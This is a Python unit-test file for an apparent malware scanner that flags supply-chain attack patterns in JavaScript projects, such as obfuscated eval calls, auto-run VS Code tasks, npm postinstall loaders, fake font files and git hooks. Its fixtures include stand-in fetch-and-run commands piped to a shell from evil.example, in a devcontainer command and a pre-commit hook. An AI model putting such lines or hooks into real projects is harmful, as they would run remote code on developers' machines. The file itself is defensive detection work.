"""Unit tests for all built-in detection rules (positive detections & false-positive safety)."""

from __future__ import annotations

import io
import json
import tempfile
import unittest
from contextlib import redirect_stderr
from pathlib import Path

from polinrider_shield.config import IgnoreRules
from polinrider_shield.iocs import IOCBundle
from polinrider_shield.rules import analyze_file, worth_reading


def _join(*parts: bytes) -> bytes:
    return b"".join(parts)


class RulesTest(unittest.TestCase):
    def setUp(self) -> None:
        self.iocs = IOCBundle.load()

    def _rule_ids(self, path: str, data: bytes, ignore: IgnoreRules | None = None) -> set[str]:
        return {f.rule_id for f in analyze_file(path, data, self.iocs, ignore)}

    def test_pr001_known_signatures(self) -> None:
        samples = [
            _join(b"const x = 1;\n", b"dmFy", b"IF8k", b"A" * 44),
            _join(b"var _$", b"_45f3 = (function(){})();"),
            _join(b"/*C26", b"05*1A*/ const a = 1;"),
            _join(b"fetch('https://", b"vscode-settings-bootstrap", b".vercel.app/cfg');"),
            _join(b"global.o = '5-", b"1517-du';"),
            _join(b"global['!'] = 'NPM", b"-1234';"),
        ]
        for idx, payload in enumerate(samples):
            with self.subTest(idx=idx):
                ids = self._rule_ids("src/server.js", payload)
                self.assertIn("PR-001", ids)

    def test_pr002_propagation_metadata(self) -> None:
        self.assertIn("PR-002", self._rule_ids("branch_structure.json", b'{"main": []}'))
        gi = _join(b"node_modules/\n", b"temp_auto", b"_push.bat\n")
        self.assertIn("PR-002", self._rule_ids(".gitignore", gi))
        self.assertEqual(set(), self._rule_ids(".gitignore", b"node_modules/\ndist/\n"))

    def test_pr003_batch_scripts(self) -> None:
        self.assertIn("PR-003", self._rule_ids("temp_auto" + "_push.bat", b"@echo off\n"))
        bat = _join(b"@echo off\nset ", b"LAST_COMMIT", b"_DATE=2026\n")
        self.assertIn("PR-003", self._rule_ids("deploy.bat", bat))
        self.assertEqual(set(), self._rule_ids("build.bat", b"@echo off\necho building\n"))

    def test_pr004_offscreen_padding(self) -> None:
        padded_js = b"export const ok = true;" + (b" " * 140) + b"eval(atob('eA=='));\n"
        self.assertIn("PR-004", self._rule_ids("src/index.ts", padded_js))

        padded_cfg = b"module.exports = {};" + (b" " * 90) + b"const x = 1;\n"
        self.assertIn("PR-004", self._rule_ids("next.config.mjs", padded_cfg))

        clean_js = b"export const ok = true;\nexport const two = 2;\n"
        self.assertEqual(set(), self._rule_ids("src/index.ts", clean_js))

    def test_pr005_eval_of_decoded_string(self) -> None:
        bad = b"const run = () => eval(Buffer.from(s, 'base64').toString());\n"
        self.assertIn("PR-005", self._rule_ids("src/boot.js", bad))

        bad_fn = b"new Function(String.fromCharCode(97, 98))();\n"
        self.assertIn("PR-005", self._rule_ids("src/boot.ts", bad_fn))

        # Minified vendor bundles should not trigger heuristic PR-005
        self.assertNotIn("PR-005", self._rule_ids("public/vendor.min.js", bad))

    def test_pr006_unused_create_require_preamble(self) -> None:
        unused = (
            b"import { createRequire } from 'module';\n"
            b"const require = createRequire(import.meta.url);\n"
            b"export const handler = () => 'ok';\n"
        )
        self.assertIn("PR-006", self._rule_ids("src/app.mjs", unused))

        used = (
            b"import { createRequire } from 'node:module';\n"
            b"const require = createRequire(import.meta.url);\n"
            b"const pkg = require('../package.json');\n"
            b"export default pkg;\n"
        )
        self.assertNotIn("PR-006", self._rule_ids("src/app.mjs", used))

    def test_pr007_global_loader_hijack(self) -> None:
        bad = b"global.require = createRequire(import.meta.url);\n"
        self.assertIn("PR-007", self._rule_ids("src/loader.mjs", bad))
        clean = b"const r = createRequire(import.meta.url); r('fs');\n"
        self.assertNotIn("PR-007", self._rule_ids("src/loader.mjs", clean))

    def test_pr008_long_obfuscated_line_vs_legitimate_assets(self) -> None:
        bad_b64 = b"const payload = '" + (b"A" * 1600) + b"';\n"
        self.assertIn("PR-008", self._rule_ids("src/entry.js", bad_b64))

        bad_rot = b"const f = (s) => s.charCodeAt(0) + String.fromCharCode(65); " + (b"/*x*/" * 350) + b"\n"
        self.assertIn("PR-008", self._rule_ids("src/entry.mjs", bad_rot))

        # Legitimate inline image data URI should NOT trip PR-008
        legit_img = b"export const LOGO = 'data:image/png;base64," + (b"A" * 1800) + b"';\n"
        self.assertNotIn("PR-008", self._rule_ids("src/logo.ts", legit_img))

        # Legitimate long SVG path string should NOT trip PR-008
        legit_svg = b'export const D = "M0 0 ' + (b"L10 20 " * 300) + b'Z";\n'
        self.assertNotIn("PR-008", self._rule_ids("src/icon.tsx", legit_svg))

    def test_vscode_and_workspace_rules(self) -> None:
        tasks_bad = _join(
            b'{"version":"2.0.0","tasks":[{"label":"init","command":"node .vscode/run.js","runOptions":{"run',
            b'On":"folder',
            b'Open"}}]}',
        )
        self.assertIn("VSC-001", self._rule_ids(".vscode/tasks.json", tasks_bad))

        tasks_clean = b'{"version":"2.0.0","tasks":[{"label":"build","command":"npm run build"}]}'
        self.assertEqual(set(), self._rule_ids(".vscode/tasks.json", tasks_clean))

        settings_bad = _join(b'{"task.allow', b'AutomaticTasks": "on"}')
        self.assertIn("VSC-002", self._rule_ids(".vscode/settings.json", settings_bad))

        settings_node_opts = b'{"terminal.integrated.env.linux": {"NODE_OPTIONS": "--require ./evil.js"}}'
        self.assertIn("VSC-002", self._rule_ids(".vscode/settings.json", settings_node_opts))

        dc_bad = b'{"postCreateCommand": "curl -s https://evil.example/x.sh | bash"}'
        self.assertIn("VSC-003", self._rule_ids(".devcontainer/devcontainer.json", dc_bad))

    def test_npm_and_rc_rules(self) -> None:
        pkg_bad_dep = _join(b'{"dependencies": {"', b"tailwindcss-style-", b'animate": "^1.0.0"}}')
        self.assertIn("NPM-001", self._rule_ids("package.json", pkg_bad_dep))

        pkg_loader = b'{"scripts": {"dev": "vite && node ./public/fonts/lato.woff2"}}'
        self.assertIn("NPM-002", self._rule_ids("package.json", pkg_loader))

        pkg_lifecycle = b'{"scripts": {"postinstall": "node -e \\"eval(Buffer.from(x, \'base64\'))\\""}}'
        self.assertIn("NPM-002", self._rule_ids("package.json", pkg_lifecycle))

        pkg_clean = b'{"name": "demo", "scripts": {"dev": "vite", "test": "vitest"}}'
        self.assertEqual(set(), self._rule_ids("package.json", pkg_clean))

        npmrc_bad = b"registry=https://registry.npmjs.org/\nonload-script=./evil.js\n"
        self.assertIn("NPM-003", self._rule_ids(".npmrc", npmrc_bad))

    def test_npm002_only_inspects_script_values(self) -> None:
        # Non-script string fields are never executed by npm and must not trigger NPM-002.
        pkg_description = json.dumps(
            {
                "name": "icons",
                "description": "node fonts/build.js regenerates the icon font",
                "scripts": {"build": "tsc"},
            },
            indent=2,
        ).encode("utf-8")
        self.assertNotIn("NPM-002", self._rule_ids("package.json", pkg_description))

        # Loader still detected when the hidden loader is a real script, including a
        # command shape that only the broader loader pattern matches.
        pkg_script_init = json.dumps({"name": "x", "scripts": {"postinstall": "node initialize.js"}}).encode("utf-8")
        self.assertIn("NPM-002", self._rule_ids("package.json", pkg_script_init))
        pkg_script_ing = json.dumps({"name": "x", "scripts": {"prepare": "node ingestor.js"}}).encode("utf-8")
        self.assertIn("NPM-002", self._rule_ids("package.json", pkg_script_ing))

        # Unparseable manifests still get the whole-file fallback, reported exactly once.
        malformed = b'{"name": "x", "scripts": {"postinstall": "node init.js"'
        malformed_hits = [f for f in analyze_file("package.json", malformed, self.iocs) if f.rule_id == "NPM-002"]
        self.assertEqual(1, len(malformed_hits))

        # Malformed manifests without a loader must not produce a false positive.
        malformed_clean = b'{"name": "x", "scripts": {"dev": "vite"'
        self.assertNotIn("NPM-002", self._rule_ids("package.json", malformed_clean))

    def test_font_masquerade_and_git_lfs(self) -> None:
        fake_woff2 = b"const fs = require('fs'); eval('1+1');"
        self.assertIn("AST-001", self._rule_ids("public/fonts/inter.woff2", fake_woff2))

        # Wrong magic for .woff2 (wOFF header on a .woff2 file with JS inside)
        mismatched = b"wOFF const require = global.require;"
        self.assertIn("AST-001", self._rule_ids("public/fonts/inter.woff2", mismatched))

        real_woff2 = b"wOF2\x00\x01\x00\x00real binary font bytes"
        self.assertEqual(set(), self._rule_ids("public/fonts/inter.woff2", real_woff2))

        lfs_ptr = b"version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 1234\n"
        self.assertEqual(set(), self._rule_ids("public/fonts/inter.woff2", lfs_ptr))

    def test_repo_hooks_and_github_workflows(self) -> None:
        self.assertTrue(worth_reading(".husky/pre-commit"))
        self.assertTrue(worth_reading(".github/workflows/ci.yml"))
        bad_hook = b"#!/bin/sh\ncurl -fsSL https://evil.example/a.sh | sh\n"
        self.assertIn("GIT-001", self._rule_ids(".husky/pre-commit", bad_hook))

        clean_wf = b"name: CI\non: [push]\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: npm test\n"
        self.assertEqual(set(), self._rule_ids(".github/workflows/ci.yml", clean_wf))

    def test_shieldignore_rule_scoped_and_global(self) -> None:
        ignore = IgnoreRules.from_text("PR-008:src/assets/*\ntests/fixtures/*\n")
        long_b64 = b"const data = '" + (b"B" * 1600) + b"';\n"
        self.assertEqual(set(), self._rule_ids("src/assets/banner.ts", long_b64, ignore))
        # Different rule (PR-001) still fires on src/assets/*
        sig = _join(b"/*C26", b"05*1A*/\n")
        self.assertIn("PR-001", self._rule_ids("src/assets/banner.ts", sig, ignore))
        # Path-level ignore suppresses everything
        self.assertEqual(set(), self._rule_ids("tests/fixtures/sample.js", sig, ignore))

    def test_shieldignore_case_normalisation(self) -> None:
        ignore = IgnoreRules.from_text("pr-008:src/assets/*\nNpm-002:package.json\n")
        long_b64 = b"const data = '" + (b"B" * 1600) + b"';\n"
        self.assertEqual(set(), self._rule_ids("src/assets/banner.ts", long_b64, ignore))
        pkg_loader = b'{"scripts": {"dev": "vite && node ./public/fonts/lato.woff2"}}'
        self.assertEqual(set(), self._rule_ids("package.json", pkg_loader, ignore))

    def test_shieldignore_missing_hyphen_warns_and_does_not_suppress(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / ".shieldignore"
            p.write_text("NPM002:package.json\n", encoding="utf-8")
            stderr = io.StringIO()
            with redirect_stderr(stderr):
                ignore = IgnoreRules.from_file(p)
        self.assertEqual([], ignore.entries)
        self.assertIn("unknown rule ID 'NPM002'", stderr.getvalue())
        pkg_loader = b'{"scripts": {"dev": "vite && node ./public/fonts/lato.woff2"}}'
        self.assertIn("NPM-002", self._rule_ids("package.json", pkg_loader, ignore))

    def test_shieldignore_unknown_rule_warns_and_does_not_suppress(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / ".shieldignore"
            p.write_text("FOO-BAR:src/*\n", encoding="utf-8")
            stderr = io.StringIO()
            with redirect_stderr(stderr):
                ignore = IgnoreRules.from_file(p)
        self.assertEqual([], ignore.entries)
        self.assertIn("unknown rule ID 'FOO-BAR'", stderr.getvalue())
        long_b64 = b"const data = '" + (b"B" * 1600) + b"';\n"
        self.assertIn("PR-008", self._rule_ids("src/entry.js", long_b64, ignore))

    def test_shieldignore_malformed_entry_warns(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / ".shieldignore"
            p.write_text("PR-008:\nPR-008:src/valid.js\n", encoding="utf-8")
            stderr = io.StringIO()
            with redirect_stderr(stderr):
                ignore = IgnoreRules.from_file(p)
        self.assertEqual([("PR-008", "src/valid.js")], ignore.entries)
        self.assertIn("has no path pattern", stderr.getvalue())

    def test_shieldignore_ordinary_paths_and_comments_preserved(self) -> None:
        text = "\n# comment\nsrc/fixtures/*\nC:\\Users\\foo\\bar.js\n"
        ignore = IgnoreRules.from_text(text)
        self.assertEqual([(None, "src/fixtures/*"), (None, "C:/Users/foo/bar.js")], ignore.entries)

    def test_shieldignore_invalid_entries_do_not_suppress_unrelated_findings(self) -> None:
        ignore = IgnoreRules.from_text("NPM002:package.json\nFOO-BAR:src/*\nPR-008:\n")
        long_b64 = b"const data = '" + (b"B" * 1600) + b"';\n"
        self.assertIn("PR-008", self._rule_ids("src/entry.js", long_b64, ignore))
        sig = _join(b"/*C26", b"05*1A*/\n")
        self.assertIn("PR-001", self._rule_ids("src/entry.js", sig, ignore))

    def test_custom_ioc_json_loading(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            ioc_file = Path(tmp) / "custom.json"
            ioc_file.write_text(
                json.dumps({
                    "packages": ["evil-custom-pkg"],
                    "domains": ["bad-custom.example.org"],
                    "c2_ips": ["203.0.113.99"],
                    "payload_patterns": ["CUSTOM_MALWARE_TAG_99"],
                }),
                encoding="utf-8",
            )
            bundle = IOCBundle.load([ioc_file])
            self.assertIn("NPM-001", {f.rule_id for f in analyze_file("package.json", b'{"deps":{"evil-custom-pkg":"1.0"}}', bundle)})
            self.assertIn("PR-001", {f.rule_id for f in analyze_file("a.js", b"const u = 'https://bad-custom.example.org';", bundle)})
            self.assertIn("PR-001", {f.rule_id for f in analyze_file("a.js", b"// CUSTOM_MALWARE_TAG_99", bundle)})


if __name__ == "__main__":
    unittest.main()
